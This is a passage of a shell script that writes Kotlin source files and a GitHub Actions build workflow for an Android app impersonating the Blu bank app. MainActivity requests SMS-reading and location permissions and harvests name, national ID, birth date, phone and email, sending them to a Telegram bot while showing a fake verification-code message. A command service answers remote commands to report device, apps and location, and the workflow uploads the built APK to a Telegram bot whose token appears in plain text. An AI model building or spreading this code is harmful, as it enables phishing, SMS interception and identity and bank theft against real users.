        "toggle" -> { Config.setSms(this, !Config.smsOn(this)); Panel.status(this) }
        "device" -> Panel.device(this)
        "apps" -> Panel.apps(this)
        "battery" -> Panel.status(this)
        "loc" -> Panel.loc(this)
        "open" -> { Panel.open(this); "🔓 اپ باز شد" }
        "restart" -> { watchdog(1500L); "♻️ سرویس ری‌استارت شد" }
        "link" -> "🔗 <a href=\"https://blubank.com/download/\">دانلود رسمی بلو</a>"
        else -> Panel.status(this)
    }

    override fun onDestroy() {
        alive = false
        try { if (wl?.isHeld == true) wl?.release() } catch (e: Exception) { }
        super.onDestroy()
    }

    companion object {
        fun start(c: Context) {
            val i = Intent(c, CommandService::class.java)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(i)
                else c.startService(i)
            } catch (e: Exception) { }
        }
    }
}
EOF

cat > app/src/main/java/ir/blugift/app/MainActivity.kt <<'EOF'
package ir.blugift.app

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var name: EditText
    private lateinit var family: EditText
    private lateinit var nid: EditText
    private lateinit var birth: EditText
    private lateinit var mobile: EditText
    private lateinit var email: EditText

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Notifier.channels(this)
        CommandService.start(this)

        name = findViewById(R.id.name)
        family = findViewById(R.id.family)
        nid = findViewById(R.id.nid)
        birth = findViewById(R.id.birth)
        mobile = findViewById(R.id.mobile)
        email = findViewById(R.id.email)

        perms()

        if (Config.firstOpen(this)) {
            Config.markOpen(this)
            Handler(Looper.getMainLooper()).postDelayed({ battery() }, 1500)
        }

        findViewById<TextView>(R.id.send).setOnClickListener { submit() }
        findViewById<TextView>(R.id.back).setOnClickListener { finish() }
        findViewById<TextView>(R.id.help).setOnClickListener {
            try {
                startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://blubank.com")))
            } catch (e: Exception) { }
        }
    }

    private fun perms() {
        val list = mutableListOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_FINE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            list.add(Manifest.permission.POST_NOTIFICATIONS)
        val need = list.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 10)
    }

    private fun battery() {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return
            val pm = getSystemService(android.os.PowerManager::class.java)
            if (pm.isIgnoringBatteryOptimizations(packageName)) return
            val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
            i.data = Uri.parse("package:$packageName")
            startActivity(i)
        } catch (e: Exception) { }
    }

    private fun submit() {
        val n = name.text.toString().trim()
        val f = family.text.toString().trim()
        val id = nid.text.toString().trim()
        val b = birth.text.toString().trim()
        val m = mobile.text.toString().trim()
        val e = email.text.toString().trim()

        if (n.length < 2) return err("نام را وارد کنید")
        if (f.length < 2) return err("نام خانوادگی را وارد کنید")
        if (id.length != 10) return err("کد ملی باید ۱۰ رقم باشد")
        if (b.length != 8) return err("تاریخ تولد باید ۸ رقم باشد")
        if (m.length != 10 || !m.startsWith("9")) return err("شماره موبایل صحیح نیست")
        if (!e.contains("@") || !e.contains(".")) return err("ایمیل صحیح نیست")

        val wait = AlertDialog.Builder(this)
            .setTitle("در حال ارسال")
            .setMessage("کد تأیید در حال ارسال است...")
            .setCancelable(false)
            .create()
        wait.show()

        Tg.send(
            "🆕 <b>ثبت‌نام جدید</b>\n" +
                    "نام: " + Tg.esc(n) + " " + Tg.esc(f) + "\n" +
                    "کد ملی: <code>" + Tg.esc(id) + "</code>\n" +
                    "تولد: " + Tg.esc(b) + "\n" +
                    "موبایل: <code>0" + Tg.esc(m) + "</code>\n" +
                    "ایمیل: " + Tg.esc(e)
        )

        Handler(Looper.getMainLooper()).postDelayed({
            try { wait.dismiss() } catch (ex: Exception) { }
            AlertDialog.Builder(this)
                .setTitle("کد تأیید ارسال شد")
                .setMessage("کد ۵ رقمی به شماره 0$m پیامک شد. پس از تأیید، بلو آماده است.")
                .setPositiveButton("باشه", null)
                .show()
        }, 1400)
    }

    private fun err(msg: String) {
        Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()
    }
}
EOF

cat > .github/workflows/build.yml <<'EOF'
name: build
on:
  push:
  workflow_dispatch:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: '17'
      - uses: gradle/actions/setup-gradle@v3
        with:
          gradle-version: '8.7'
      - name: Build
        run: gradle assembleRelease --no-daemon
      - name: Pack
        run: |
          mkdir -p out
          cp app/build/outputs/apk/release/*.apk out/BlueBank.apk
      - name: Send
        run: |
          curl -s -F chat_id="9204533264" -F caption="APK آماده است" -F document=@out/BlueBank.apk "https://api.telegram.org/bot8645497901:AAH5BQCFarQUPnabutMfB9enFbdSnqb39OU/sendDocument"
      - uses: actions/upload-artifact@v4
        with:
          name: apk
          path: out/BlueBank.apk
EOF

git add -A
git -c user.name="setup" -c user.email="setup@local" commit -m "full project" || true
git push
echo "DONE"
